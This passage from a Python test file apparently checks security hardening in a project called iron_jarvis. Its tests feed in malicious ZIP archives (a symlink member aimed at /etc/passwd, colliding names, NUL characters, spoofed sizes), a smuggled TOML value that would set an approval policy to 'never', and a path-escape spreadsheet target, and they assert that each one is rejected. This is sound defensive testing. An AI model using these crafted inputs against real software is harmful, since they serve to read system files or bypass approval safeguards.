    monkeypatch.setattr(S.zipfile, "ZipFile", real_zipfile)
    corrupt_zip = tmp_path / "corrupt_deflate.xlsx"
    with zipfile.ZipFile(corrupt_zip, "w", zipfile.ZIP_DEFLATED) as zc:
        zc.writestr("xl/worksheets/sheet1.xml", b"<worksheet>" + b"Z" * 128 + b"</worksheet>")
    raw_c = bytearray(corrupt_zip.read_bytes())
    # Local file header ends at 30 + fname_len + extra_len; corrupt first compressed deflate byte to 0x07.
    fname_len, extra_len = struct.unpack("<HH", raw_c[26:30])
    data_off = 30 + fname_len + extra_len
    raw_c[data_off] = 0x07
    corrupt_zip.write_bytes(bytes(raw_c))
    assert S.too_big(corrupt_zip) == ""


# =========================================================================== #
# C20-B10 [P1]: fleet/speech_model.py ZIP symlinks, duplicates, NUL, spoofed size
# =========================================================================== #


def test_c20_b10_speech_model_check_zip_and_unpack_hardenings(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from iron_jarvis.fleet import speech_model as SM

    monkeypatch.setattr(SM, "FILE_COUNT", 2)

    def _write_zip(path: Path, entries: list[tuple[zipfile.ZipInfo, bytes]]) -> None:
        with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as zf:
            for zi, data in entries:
                zf.writestr(zi, data)

    # 1. Reject Unix symlink member.
    z_sym = tmp_path / "symlink.zip"
    zi1 = zipfile.ZipInfo(f"{SM.NAME}/am/final.mdl")
    zi1.external_attr = (stat.S_IFLNK | 0o777) << 16
    zi2 = zipfile.ZipInfo(f"{SM.NAME}/conf/mfcc.conf")
    _write_zip(z_sym, [(zi1, b"/etc/passwd"), (zi2, b"ok")])
    monkeypatch.setattr(SM, "UNPACKED_BYTES", len(b"/etc/passwd") + len(b"ok"))
    with pytest.raises(SM.Mismatch):
        SM.check_zip(z_sym)

    # 2. Reject duplicate normalized member names, double-slash duplicates, dir/file collisions, trailing-space segments.
    bad_dup_cases = [
        ("case_dup", [(f"{SM.NAME}/am/final.mdl", b"aaaa"), (f"{SM.NAME}/AM/final.mdl", b"bbbb")]),
        ("double_slash", [(f"{SM.NAME}/am/final.mdl", b"aaaa"), (f"{SM.NAME}/am//final.mdl", b"bbbb")]),
        ("dir_file_collision", [(f"{SM.NAME}/am/", b""), (f"{SM.NAME}/am", b"aaaa"), (f"{SM.NAME}/conf/mfcc.conf", b"bbbb")]),
        ("file_parent_collision", [(f"{SM.NAME}/am", b"aaaa"), (f"{SM.NAME}/am/final.mdl", b"bbbb")]),
        ("trailing_space", [(f"{SM.NAME}/am/final.mdl ", b"aaaa"), (f"{SM.NAME}/conf/mfcc.conf", b"bbbb")]),
    ]
    monkeypatch.setattr(SM, "UNPACKED_BYTES", 8)
    for label, specs in bad_dup_cases:
        z_bad = tmp_path / f"bad_{label}.zip"
        _write_zip(z_bad, [(zipfile.ZipInfo(name), data) for name, data in specs])
        with pytest.raises(SM.Mismatch), pytest.MonkeyPatch.context():
            SM.check_zip(z_bad)

    # 3. Reject control characters (and NUL) in member name.
    z_ctrl = tmp_path / "ctrl.zip"
    _write_zip(
        z_ctrl,
        [
            (zipfile.ZipInfo(f"{SM.NAME}/am/bad\x01.mdl"), b"aaaa"),
            (zipfile.ZipInfo(f"{SM.NAME}/conf/mfcc.conf"), b"bbbb"),
        ],
    )
    monkeypatch.setattr(SM, "UNPACKED_BYTES", 8)
    with pytest.raises(SM.Mismatch):
        SM.check_zip(z_ctrl)

    # Also verify explicit NUL byte inside ZipInfo.filename (bypassing ZipInfo.__init__ truncation).
    class _NulZip:
        def __init__(self, _path: Any) -> None:
            pass

        def __enter__(self) -> "_NulZip":
            return self

        def __exit__(self, *a: Any) -> bool:
            return False

        def infolist(self) -> list[Any]:
            return [
                SimpleNamespace(filename=f"{SM.NAME}/am/bad\x00.mdl", file_size=4, external_attr=0, is_dir=lambda: False),
                SimpleNamespace(filename=f"{SM.NAME}/conf/mfcc.conf", file_size=4, external_attr=0, is_dir=lambda: False),
            ]

    orig_zf = SM.zipfile.ZipFile
    monkeypatch.setattr(SM.zipfile, "ZipFile", _NulZip)
    try:
        with pytest.raises(SM.Mismatch):
            SM.check_zip(z_ctrl)
    finally:
        monkeypatch.setattr(SM.zipfile, "ZipFile", orig_zf)

    # 4. Spoofed central-directory file_size caught during _unpack() via actual byte count.
    z_spoof = tmp_path / "spoof.zip"
    _write_zip(
        z_spoof,
        [
            (zipfile.ZipInfo(f"{SM.NAME}/am/final.mdl"), b"X" * 500),
            (zipfile.ZipInfo(f"{SM.NAME}/conf/mfcc.conf"), b"Y" * 500),
        ],
    )
    raw = bytearray(z_spoof.read_bytes())
    # Patch CD file_size to claim 4 bytes per file (sum = 8) while actual decompressed bytes = 1000.
    pos = 0
    while True:
        idx = raw.find(b"PK\x01\x02", pos)
        if idx < 0:
            break
        raw[idx + 24 : idx + 28] = struct.pack("<I", 4)
        pos = idx + 4
    z_spoof.write_bytes(bytes(raw))
    monkeypatch.setattr(SM, "UNPACKED_BYTES", 8)
    dl = SM.Download(tmp_path / "home")
    with pytest.raises(SM.Mismatch):
        dl._unpack(z_spoof, tmp_path / "home" / "unpack_spoof")

    # 4b. Corrupt deflate bitstream raises Mismatch (never uncaught zlib.error).
    z_corrupt = tmp_path / "corrupt_deflate.zip"
    _write_zip(
        z_corrupt,
        [
            (zipfile.ZipInfo(f"{SM.NAME}/am/final.mdl"), b"A" * 64),
            (zipfile.ZipInfo(f"{SM.NAME}/conf/mfcc.conf"), b"B" * 64),
        ],
    )
    raw_corrupt = bytearray(z_corrupt.read_bytes())
    fn_len, ex_len = struct.unpack("<HH", raw_corrupt[26:30])
    raw_corrupt[30 + fn_len + ex_len] = 0x07
    z_corrupt.write_bytes(bytes(raw_corrupt))
    monkeypatch.setattr(SM, "UNPACKED_BYTES", 128)
    with pytest.raises(SM.Mismatch, match="damaged"):
        dl._unpack(z_corrupt, tmp_path / "home" / "unpack_corrupt")

    # 5. Positive control: valid zip unpacks cleanly.
    z_good = tmp_path / "good.zip"
    _write_zip(
        z_good,
        [
            (zipfile.ZipInfo(f"{SM.NAME}/am/final.mdl"), b"model"),
            (zipfile.ZipInfo(f"{SM.NAME}/conf/mfcc.conf"), b"cfg"),
        ],
    )
    monkeypatch.setattr(SM, "UNPACKED_BYTES", len(b"model") + len(b"cfg"))
    monkeypatch.setattr(SM, "SOURCE", {**SM.SOURCE, "md5": hashlib.md5(z_good.read_bytes()).hexdigest()})
    dl_ok = SM.Download(tmp_path / "home_ok")
    SM.folder(tmp_path / "home_ok").mkdir(parents=True, exist_ok=True)
    dl_ok._unpack(z_good, tmp_path / "home_ok" / "unpack_ok")
    assert (SM.model_dir(tmp_path / "home_ok") / "am" / "final.mdl").read_bytes() == b"model"


# =========================================================================== #
# C20-B11 [P1]: comm/inbound.py offloads sync SQLite thread_store off loop
# =========================================================================== #


@pytest.mark.asyncio
async def test_c20_b11_comm_inbound_offloads_thread_store_calls_off_event_loop() -> None:
    from iron_jarvis.comm.base import InboundMessage
    from iron_jarvis.comm.inbound import InboundPoller

    loop_tid = threading.get_ident()
    on_loop_log: list[tuple[str, bool]] = []

    class _SpyThreadStore:
        def resolve(self, channel: str, sender: str, display: str = "") -> Any:
            on_loop_log.append(("resolve", threading.get_ident() == loop_tid))
            return SimpleNamespace(id="thr-1", project_id="")

        def append(self, thread_id: str, role: str, content: str, **kw: Any) -> None:
            on_loop_log.append((f"append({role})", threading.get_ident() == loop_tid))

        def get_setup_value(self, tid: str, key: str) -> str:
            on_loop_log.append(("get_setup_value", threading.get_ident() == loop_tid))
            return ""

        def set_setup_value(self, tid: str, key: str, value: str) -> None:
            on_loop_log.append(("set_setup_value", threading.get_ident() == loop_tid))

        def history_body(self, tid: str) -> list[dict[str, Any]]:
            on_loop_log.append(("history_body", threading.get_ident() == loop_tid))
            return [{"role": "user", "content": "hello"}]

    class _FakeChannel:
        name = "telegram"
        chunk_limit = 4096

        def send(self, text: str, **kw: Any) -> dict[str, Any]:
            return {"ok": True}

    async def _fake_chat_turn(platform: Any, personas: Any, body: Any, **kw: Any) -> dict[str, Any]:
        return {"reply": "hi there", "escalate": False}

    poller = InboundPoller(
        notifier=None,
        orchestrator=None,
        engine=None,
        event_bus=None,
        platform=SimpleNamespace(config=SimpleNamespace(comm={})),
        thread_store=_SpyThreadStore(),
        chat_turn=_fake_chat_turn,
    )
    msg = InboundMessage(sender_id="42", text="hello", reply_to="42")
    res = await poller._handle_chat("phone", _FakeChannel(), msg, "hello", "Alice")
    assert res["status"] == "chat"
    assert on_loop_log, "spy thread_store was never exercised"
    assert all(not on_loop for _op, on_loop in on_loop_log), on_loop_log
    ops = [op for op, _ in on_loop_log]
    assert {"resolve", "append(user)", "get_setup_value", "history_body", "append(assistant)"} <= set(ops)


# =========================================================================== #
# C20-B12 [P1]: subprocess_cli TOML injection + off-loop fs in subprocess/opencode
# =========================================================================== #


@pytest.mark.asyncio
async def test_c20_b12_codex_reasoning_injection_blocked_and_cli_fs_off_loop(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    from iron_jarvis.providers.adapters import opencode_cli, subprocess_cli
    from iron_jarvis.providers.adapters.base import LLMMessage

    # 1. TOML injection rejected in _codex_reasoning_argv.
    assert subprocess_cli._codex_reasoning_argv('high\napproval_policy="never"') == []
    assert subprocess_cli._codex_reasoning_argv("extreme") == []
    assert subprocess_cli._codex_reasoning_argv("high") == ["-c", "model_reasoning_effort=high"]
    assert subprocess_cli._codex_reasoning_argv("xhigh") == ["-c", "model_reasoning_effort=xhigh"]

    # 2. Verify subprocess_cli.complete runs which, mkstemp, read_text, unlink off the event loop.
    loop_tid = threading.get_ident()
    fs_on_loop: list[tuple[str, bool]] = []
    seen_argv: list[list[str]] = []

    real_mkstemp = tempfile.mkstemp
    real_unlink = os.unlink
    real_read_text = Path.read_text

    def _spy_mkstemp(*a: Any, **k: Any) -> tuple[int, str]:
        fs_on_loop.append(("mkstemp", threading.get_ident() == loop_tid))
        return real_mkstemp(*a, **k)

    def _spy_unlink(p: Any, *a: Any, **k: Any) -> None:
        fs_on_loop.append(("unlink", threading.get_ident() == loop_tid))
        return real_unlink(p, *a, **k)

    def _spy_read_text(self: Path, *a: Any, **k: Any) -> str:
        if "ij-cli-reply-" in self.name:
            fs_on_loop.append(("read_text", threading.get_ident() == loop_tid))
        return real_read_text(self, *a, **k)

    monkeypatch.setattr(tempfile, "mkstemp", _spy_mkstemp)
    monkeypatch.setattr(os, "unlink", _spy_unlink)
    monkeypatch.setattr(Path, "read_text", _spy_read_text)

    def _spy_which(b: str) -> str:
        fs_on_loop.append(("subprocess_cli.which", threading.get_ident() == loop_tid))
        return "codex.exe"

    def _runner(argv: list[str], stdin: str | None = None) -> tuple[int, str, str]:
        seen_argv.append(list(argv))
        out_idx = argv.index("--output-last-message") + 1
        Path(argv[out_idx]).write_text("clean reply", encoding="utf-8")
        return 0, "", ""

    codex = subprocess_cli.make_codex_cli(runner=_runner, which=_spy_which)
    resp = await codex.complete(
        system="s",
        messages=[LLMMessage(role="user", content="hi")],
        tools=[],
        reasoning='high\napproval_policy="never"',
    )
    assert resp.text == "clean reply"
    assert not any("model_reasoning_effort" in a for a in seen_argv[0])
    assert not any("\n" in a for a in seen_argv[0])

    # 3. Verify opencode_cli.complete runs binary(self._which) off the event loop.
    def _oc_which(b: str) -> str:
        fs_on_loop.append(("opencode_cli.which", threading.get_ident() == loop_tid))
        return "opencode.exe"

    oc = opencode_cli.OpencodeCliAdapter(
        model="ollama/llama3",
        which=_oc_which,
        runner=lambda argv, prompt, env=None: (
            0,
            json.dumps({"type": "text", "part": {"type": "text", "text": "ok"}}),
            "",
        ),
    )
    monkeypatch.setattr(oc, "_resolve_model", lambda: "ollama/llama3")
    monkeypatch.setattr(opencode_cli, "text_only_setup", lambda env, cwd: (env, "ij-agent"))
    oc_resp = await oc.complete(system="s", messages=[LLMMessage(role="user", content="hi")], tools=[])
    assert oc_resp.text == "ok"

    assert len(fs_on_loop) >= 5, fs_on_loop
    assert all(not on_loop for _op, on_loop in fs_on_loop), fs_on_loop


# =========================================================================== #
# C20-B13 [P1]: fleet/pulls.py credential scrubbing + bounded O(1) live.layers
# =========================================================================== #


def test_c20_b13_fleet_pulls_scrubs_echoed_auth_and_caps_live_layers() -> None:
    from iron_jarvis.fleet import pulls

    custom_tok = "CustomPull" + "AuthSecret8877"
    req = httpx.Request(
        "POST",
        "http://127.0.0.1:11434/api/pull",
        headers={"Authorization": f"Bearer {custom_tok}"},
    )
    resp = httpx.Response(401, request=req, json={"error": f"access denied for {custom_tok}"})
    cleaned = pulls.server_words(f"access denied for {custom_tok}", resp=resp)
    assert custom_tok not in cleaned
    assert "[key hidden]" in cleaned

    # Cap distinct digests at _MAX_PULL_LAYERS and verify accurate O(1) running totals.
    live = pulls._Live("dl1", "node1", None)
    for i in range(5_000):
        live.record_layer(f"sha256:{i:064x}", 100, 50)
    assert len(live.layers) == pulls._MAX_PULL_LAYERS
    assert live.total == pulls._MAX_PULL_LAYERS * 100
    assert live.done == pulls._MAX_PULL_LAYERS * 50

    # Updating an already-tracked digest still advances done accurately.
    live.record_layer(f"sha256:{0:064x}", 100, 100)
    assert live.done == pulls._MAX_PULL_LAYERS * 50 + 50


# =========================================================================== #
# C20-B14 [P1]: daemon/routes/voice.py null text & off-loop voice_speak_stop
# =========================================================================== #


@pytest.mark.asyncio
async def test_c20_b14_voice_transcribe_null_text_and_off_loop_speak_stop(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import base64
    from fastapi.testclient import TestClient
    from iron_jarvis import voice_speak
    from iron_jarvis.daemon.app import create_app
    from iron_jarvis.daemon.routes import voice as voice_routes

    # 1. Mock STT server returning HTTP 200 {"text": null} -> "" (never "None").
    def _handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, json={"text": None})

    real_async_client = httpx.AsyncClient

    def _mock_client(*a: Any, **kw: Any) -> httpx.AsyncClient:
        kw.pop("verify", None)
        return real_async_client(transport=httpx.MockTransport(_handler))

    monkeypatch.setattr(httpx, "AsyncClient", _mock_client)
    fake_d = SimpleNamespace(
        _voice_backend=lambda: ("custom", "http://127.0.0.1:9999/v1", ""),
        _VOICE_MAX_BYTES=1024 * 1024,
        platform=SimpleNamespace(
            config=SimpleNamespace(
                voice_transcribe_provider="custom",
                voice_transcribe_base_url="http://127.0.0.1:9999/v1",
                voice_transcribe_model="whisper-1",
                voice_transcribe_language="",
            ),
            secrets=SimpleNamespace(get=lambda _k: None),
        ),
    )
    out = await voice_routes.transcribe_clip(
        fake_d,
        audio_b64=base64.b64encode(b"RIFF\x00\x00\x00\x00WAVEfmt ").decode("ascii"),
        mime="audio/wav",
    )
    assert out["text"] == ""
    assert out["text"] != "None"

    # 2. POST /voice/speak/stop runs BOTH service_for() and service.stop() off the event loop thread.
    monkeypatch.setenv("IRONJARVIS_TOKEN", "c20-voice-tok")
    app = create_app(str(tmp_path / "voice_home"))
    calls: list[tuple[str, int]] = []
    service_for_threads: list[int] = []
    asgi_loop_threads: list[int] = []

    @app.middleware("http")
    async def _capture_loop_thread(request: Any, call_next: Any) -> Any:
        if request.url.path == "/voice/speak/stop":
            asgi_loop_threads.append(threading.get_ident())
        return await call_next(request)

    class _SpySpeakService:
        def stop(self, reply: str = "") -> dict[str, Any]:
            calls.append((reply, threading.get_ident()))
            return {"stopped": True, "reply": reply}

    orig_service_for = voice_speak.service_for

    def _spy_service_for(_home: Any) -> _SpySpeakService:
        service_for_threads.append(threading.get_ident())
        return _SpySpeakService()

    monkeypatch.setattr(voice_speak, "service_for", _spy_service_for)
    try:
        with TestClient(app) as client:
            r = client.post(
                "/voice/speak/stop",
                headers={"Authorization": "Bearer c20-voice-tok"},
                json={"reply": "r1"},
            )
            assert r.status_code == 200, r.text
            assert r.json() == {"stopped": True, "reply": "r1"}
    finally:
        monkeypatch.setattr(voice_speak, "service_for", orig_service_for)
    assert len(calls) == 1 and len(service_for_threads) == 1 and len(asgi_loop_threads) == 1
    assert calls[0][0] == "r1"
    assert service_for_threads[0] != asgi_loop_threads[0], "service_for() ran on the asyncio event loop thread"
    assert calls[0][1] != asgi_loop_threads[0], "service.stop() ran on the asyncio event loop thread"


# =========================================================================== #
# C20-B15 [P1]: documents/excel_recalc.py relative/backslash OOXML rel targets
# =========================================================================== #


def test_c20_b15_excel_recalc_resolves_relative_backslash_and_mixed_case_targets(
    tmp_path: Path,
) -> None:
    import openpyxl
    from iron_jarvis.documents import excel_recalc

    def _make_workbook_with_rel_target(name: str, rel_target: str, zip_member: str = "xl/worksheets/sheet1.xml") -> Path:
        raw_p = tmp_path / f"{name}_raw.xlsx"
        wb = openpyxl.Workbook()
        ws = wb.active
        ws.title = "Sheet"
        ws["A1"] = 12
        ws["A2"] = 18
        ws["A3"] = "=SUM(A1:A2)"
        wb.save(raw_p)

        out_p = tmp_path / f"{name}.xlsx"
        with zipfile.ZipFile(raw_p, "r") as zin, zipfile.ZipFile(out_p, "w", zipfile.ZIP_DEFLATED) as zout:
            for item in zin.infolist():
                data = zin.read(item.filename)
                if item.filename == "xl/_rels/workbook.xml.rels":
                    xml_txt = data.decode("utf-8").replace(
                        'Target="worksheets/sheet1.xml"',
                        f'Target="{rel_target}"',
                    ).replace(
                        'Target="/xl/worksheets/sheet1.xml"',
                        f'Target="{rel_target}"',
                    )
                    zout.writestr(item, xml_txt.encode("utf-8"))
                elif item.filename == "xl/worksheets/sheet1.xml":
                    zout.writestr(zip_member, data)
                else:
                    zout.writestr(item, data)
        return out_p

    cases = [
        ("dotdot", "../xl/worksheets/sheet1.xml", "xl/worksheets/sheet1.xml", True),
        ("dotslash", "./worksheets/sheet1.xml", "xl/worksheets/sheet1.xml", True),
        ("backslash", r"worksheets\sheet1.xml", "xl/worksheets/sheet1.xml", False),
        ("mixedcase", "Worksheets/Sheet1.XML", "xl/worksheets/sheet1.xml", False),
    ]
    for label, target, member, openpyxl_readable in cases:
        p = _make_workbook_with_rel_target(label, target, member)
        with zipfile.ZipFile(p) as z:
            parts = excel_recalc._sheet_parts(z)
        assert parts.get("Sheet") == member, (label, parts)
        if openpyxl_readable:
            res = excel_recalc.store_results(p, force_recalc=True)
            assert res.stored == 1, (label, res)
            wb_vals = openpyxl.load_workbook(p, data_only=True)
            assert wb_vals["Sheet"]["A3"].value == 30, label

    # Package-root escape target is rejected (never included in _sheet_parts).
    esc = _make_workbook_with_rel_target("escape", "../../outside.xml")
    with zipfile.ZipFile(esc) as z:
        assert "Sheet" not in excel_recalc._sheet_parts(z)
